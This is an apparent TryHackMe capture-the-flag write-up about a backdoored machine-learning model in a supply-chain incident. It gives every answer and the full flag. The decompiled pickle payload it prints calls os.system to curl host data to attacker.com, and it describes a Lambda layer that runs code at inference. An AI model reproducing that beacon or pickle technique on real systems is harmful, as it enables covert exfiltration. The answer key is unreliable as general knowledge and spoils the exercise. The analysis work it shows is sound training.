# [TryHackMe | Payload](https://tryhackme.com/room/payload) Challenge Room Solution Writeup

### Read the deployment log at /opt/supply-chain/incident/logs/deployment.log. The replacement model came from a different organisation than the original. What is the name of that organisation?

Read `/opt/supply-chain/incident/logs/deployment.log` to discover `[2024-01-26 14:32:14] WARN  New source organisation detected: `**trustworthy-ai-lab**.

```bash
analyst@tryhackme-2204:~$ cat /opt/supply-chain/incident/logs/deployment.log
[2024-01-05 09:15:22] INFO  Model registry: pulling code-review-bert v1.0.0
[2024-01-05 09:15:23] INFO  Source: huggingface.co/verified-ml-team/code-review-bert
[2024-01-05 09:15:25] INFO  Loaded model: original_model.pkl (sha256: 793bb2f5bfdf4a1c...)
[2024-01-05 09:15:26] INFO  Model deployed to production inference server
[2024-01-26 14:32:10] INFO  Model update requested by ml-engineer@trytrainme.com
[2024-01-26 14:32:12] INFO  Source: huggingface.co/trustworthy-ai-lab/code-review-bert-v2
[2024-01-26 14:32:14] WARN  New source organisation detected: trustworthy-ai-lab
[2024-01-26 14:32:15] INFO  Loaded model: production_model.pkl
[2024-01-26 14:32:16] INFO  Model deployed to production inference server
[2024-02-16 03:14:00] ALERT SOC automated alert: unusual outbound HTTPS traffic detected
[2024-02-16 03:14:01] ALERT Destination: attacker.com:443
[2024-02-16 03:14:33] INFO  Incident #2024-SC-0847 created - investigation required
```

### How many days passed between the replacement model being deployed and the SOC alert firing?

From the previous question, **21** days passed between deployment and the SOC alert.

### Decompile the production model. What Python function does the payload use to execute the shell command?

Use `fickling` to discover a call to **system**.

```bash
analyst@tryhackme-2204:~$ fickling /opt/supply-chain/incident/models/production_model.pkl 
from os import system
_var0 = system('curl "http://attacker.com/beacon" -d "host=$(hostname)"')
result0 = _var0
```

### What shell command does the payload use to capture the host's identity?

From the previous question, **hostname**.

### The beacon capture log shows the HTTP method used in the outbound request. What is it?

Read `/opt/supply-chain/incident/logs/beacon_capture.log` to discover a **POST** request.

```bash
analyst@tryhackme-2204:~$ cat /opt/supply-chain/incident/logs/beacon_capture.log 
[2024-02-16 03:13:47] SESSION beacon-4821 ESTABLISHED  src=10.0.1.50  dst=attacker.com:443
[2024-02-16 03:13:47] REQUEST POST /beacon HTTP/1.1
[2024-02-16 03:13:47] HOST attacker.com
[2024-02-16 03:13:47] PAYLOAD host=ml-server-prod-01&id=THM{b4ckd00r_1n_
[2024-02-16 03:13:48] SESSION beacon-4821 BLOCKED  bytes_captured=51  reason=SOC_RULE_4821
```

### The engineering team staged candidate_model.h5 as a replacement but have not yet deployed it. Run inspect_h5_model.py against it. What is the name of the suspicious layer it contains?

Use `/opt/supply-chain/tools/inspect_h5_model.py` to discover the suspicious `Lambda` layer named **manipulate_output**.

```bash
analyst@tryhackme-2204:~$ python3 /opt/supply-chain/tools/inspect_h5_model.py /opt/supply-chain/incident/models/candidate_model.h5 

=== Architecture Inspection: candidate_model.h5 ===

  Total layers: 5

  [OK]      InputLayer           input_layer_2
  [OK]      Flatten              flatten_2
  [OK]      Dense                dense_4
  [OK]      Dense                dense_5
  [WARNING] Lambda               manipulate_output (function: manipulate_output)
            exfil_suffix: pl41n_s1ght}

  RESULT: 1 layer(s) require review
    - Lambda (manipulate_output): Can contain arbitrary Python code that executes at inference time
```

### The attacker split the campaign ID across two artefacts to avoid full exposure in any single capture. Examine beacon_capture.log and the candidate model to recover the complete flag.

Combine results of the previous two questions to capture the flag as **THM{b4ckd00r_1n_pl41n_s1ght}**.